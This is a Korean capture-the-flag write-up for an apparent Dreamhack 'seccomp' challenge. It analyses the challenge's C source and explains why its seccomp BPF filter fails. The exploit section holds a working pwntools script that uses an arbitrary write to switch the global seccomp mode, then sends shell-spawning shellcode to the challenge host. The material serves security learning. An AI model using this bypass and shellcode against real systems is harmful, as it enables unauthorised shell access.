### 🍞 개념

---

### 🔎 코드 분석

---

```c
// gcc -o seccomp seccomp.cq
#include <stdio.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>
#include <signal.h>
#include <stddef.h>
#include <sys/prctl.h>
#include <linux/seccomp.h>
#include <linux/filter.h>
#include <linux/unistd.h>
#include <linux/audit.h>
#include <sys/mman.h>

int mode = SECCOMP_MODE_STRICT;

void alarm_handler() {
    puts("TIME OUT");
    exit(-1);
}

void initialize() {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGALRM, alarm_handler);
    alarm(60);
}

int syscall_filter() {
    #define syscall_nr (offsetof(struct seccomp_data, nr))
    #define arch_nr (offsetof(struct seccomp_data, arch))
    
    /* architecture x86_64 */
    #define REG_SYSCALL REG_RAX
    #define ARCH_NR AUDIT_ARCH_X86_64
    struct sock_filter filter[] = {
        /* Validate architecture. */
        BPF_STMT(BPF_LD+BPF_W+BPF_ABS, arch_nr),
        BPF_JUMP(BPF_JMP+BPF_JEQ+BPF_K, ARCH_NR, 1, 0),
        BPF_STMT(BPF_RET+BPF_K, SECCOMP_RET_KILL),
        /* Get system call number. */
        BPF_STMT(BPF_LD+BPF_W+BPF_ABS, syscall_nr),
        };
    
    struct sock_fprog prog = {
    .len = (unsigned short)(sizeof(filter)/sizeof(filter[0])),
    .filter = filter,
        };
    if ( prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0) == -1 ) {
        perror("prctl(PR_SET_NO_NEW_PRIVS)\n");
        return -1;
        }
    
    if ( prctl(PR_SET_SECCOMP, mode, &prog) == -1 ) {
        perror("Seccomp filter error\n");
        return -1;
        }
    return 0;
}

int main(int argc, char* argv[])
{
    void (*sc)();
    unsigned char *shellcode;
    int cnt = 0;
    int idx;
    long addr;
    long value;

    initialize();

    shellcode = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    while(1) {
        printf("1. Read shellcode\n");
        printf("2. Execute shellcode\n");
        printf("3. Write address\n");
        printf("> ");

        scanf("%d", &idx);

        switch(idx) {
            case 1:
                if(cnt != 0) {
                    exit(0);
                }

                syscall_filter();
                printf("shellcode: ");
                read(0, shellcode, 1024);
                cnt++;
                break;
            case 2:
                sc = (void *)shellcode;
                sc();
                break;
            case 3:
                printf("addr: ");
                scanf("%ld", &addr);
                printf("value: ");
                scanf("%ld", addr);
                break;
            default:
                break;
        }
    }
    return 0;
}

```

<img width="444" height="320" alt="image" src="https://github.com/user-attachments/assets/2d81b8e6-ae67-4e9e-8f7b-8dcb5a744746" />

```c
int syscall_filter() {
    #define syscall_nr (offsetof(struct seccomp_data, nr))
    #define arch_nr (offsetof(struct seccomp_data, arch))
    
    /* architecture x86_64 */
    #define REG_SYSCALL REG_RAX
    #define ARCH_NR AUDIT_ARCH_X86_64
    struct sock_filter filter[] = {
        /* Validate architecture. */
        BPF_STMT(BPF_LD+BPF_W+BPF_ABS, arch_nr),
        BPF_JUMP(BPF_JMP+BPF_JEQ+BPF_K, ARCH_NR, 1, 0),
        BPF_STMT(BPF_RET+BPF_K, SECCOMP_RET_KILL),
        /* Get system call number. */
        BPF_STMT(BPF_LD+BPF_W+BPF_ABS, syscall_nr),
        
        };
    
    struct sock_fprog prog = {
    .len = (unsigned short)(sizeof(filter)/sizeof(filter[0])),
    .filter = filter,
        };
    if ( prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0) == -1 ) {
        perror("prctl(PR_SET_NO_NEW_PRIVS)\n");
        return -1;
        }
    
    if ( prctl(PR_SET_SECCOMP, mode, &prog) == -1 ) {
        perror("Seccomp filter error\n");
        return -1;
        }
    return 0;
}
```

```c
		if ( prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0) == -1 ) {
        perror("prctl(PR_SET_NO_NEW_PRIVS)\n");
        return -1;
        }
    
    if ( prctl(PR_SET_SECCOMP, mode, &prog) == -1 ) {
        perror("Seccomp filter error\n");
        return -1;
        }
    return 0;
```

두 번의 설정이 있음

- 첫 `prctl()` → `PR_SET_NO_NEW_PRIVS` : 프로세스가 `execve()` 등을 통해 현재보다 높은 권한을 얻지 못하게 함
- 두 번째 `prctl()` → SECCOMP 설정

```c
int mode = SECCOMP_MODE_STRICT;
```

전역 변수 `mode`의 초깃값은 SECCOMP_MODE_STRICT

`STRICT` 모드가 적용되면 프로세스는 `read`, `write`, `_exit`, `sigreturn` 등 제한된 시스템 콜만 사용 가능

```c
#define ARCH_NR AUDIT_ARCH_X86_64
struct sock_filter filter[] = {
    BPF_STMT(BPF_LD+BPF_W+BPF_ABS, arch_nr),
    BPF_JUMP(BPF_JMP+BPF_JEQ+BPF_K, ARCH_NR, 1, 0),
    BPF_STMT(BPF_RET+BPF_K, SECCOMP_RET_KILL),
    BPF_STMT(BPF_LD+BPF_W+BPF_ABS, syscall_nr),
};
```

filter의 동작 과정

- 현재 시스템 콜의 아키텍처 식별값을 읽음
- 아키텍처가 x86-64인지 확인
- x86-64가 아니면 `SECCOMP_RET_KILL` 반환
- x86-64면 시스템 콜 번호를 읽음

해당 filter는 정상적으로 동작하지 않음

seccomp filter는 반드시 결론이 필요한데 어떤 경로로 가던 `ALLOW` 또는 `KILL`을 반환해야 함

지금 프로그램은 x86-64인 경우 번호를 읽기만 하고 아무것도 변환하지 않은 채 프로그램이 종료됨

이로 인해 커널이 필터 설치를 거부, 필터 설치가 실패한다

```c
#define ALLOW_SYSCALL(name) \
    BPF_JUMP(BPF_JMP+BPF_JEQ+BPF_K, __NR_##name, 0, 1), \
    BPF_STMT(BPF_RET+BPF_K, SECCOMP_RET_ALLOW)

struct sock_filter filter[] = {
    /* 1. 아키텍처 확인 */
    BPF_STMT(BPF_LD+BPF_W+BPF_ABS, arch_nr),
    BPF_JUMP(BPF_JMP+BPF_JEQ+BPF_K, ARCH_NR, 1, 0),
    BPF_STMT(BPF_RET+BPF_K, SECCOMP_RET_KILL),

    /* 2. 시스템 콜 번호 읽기 */
    BPF_STMT(BPF_LD+BPF_W+BPF_ABS, syscall_nr),

    /* 3. 번호로 판정 (원래 코드에 없던 부분) */
    ALLOW_SYSCALL(read),
    ALLOW_SYSCALL(write),
    ALLOW_SYSCALL(exit),
    ALLOW_SYSCALL(exit_group),

    /* 4. 위에 해당 안 되면 전부 죽임 (최종 결론) */
    BPF_STMT(BPF_RET+BPF_K, SECCOMP_RET_KILL),
};
```

결론적으로 `SECCOMP`가 적용되지 않았기 때문에 filter 모드를 사용할 수 있음

### 🗡️ 익스플로잇

---

```c
write_address(address of `mode`, 2)
```

#### mode 변조

임의 쓰기 취약점으로 전역 변수 `mode`에 FILTER 모드를 쓸 수 있음

```python
#!/usr/bin/env python3
from pwn import *

context.arch = "amd64"

#p = process("./seccomp")
p = remote("host3.dreamhack.games", 13387)
elf = ELF("./seccomp", checksec=False)

def write_address(addr, value):
    p.sendlineafter(b"> ", b"3")
    p.sendlineafter(b"addr: ", str(addr).encode())
    p.sendlineafter(b"value: ", str(value).encode())

def read_shellcode(shellcode):
    p.sendlineafter(b"> ", b"1")
    p.sendafter(b"shellcode: ", shellcode)

def execute_shellcode():
    p.sendlineafter(b"> ", b"2")

write_address(elf.symbols["mode"], 2)
read_shellcode(asm(shellcraft.sh()))
execute_shellcode()

p.interactive()
```
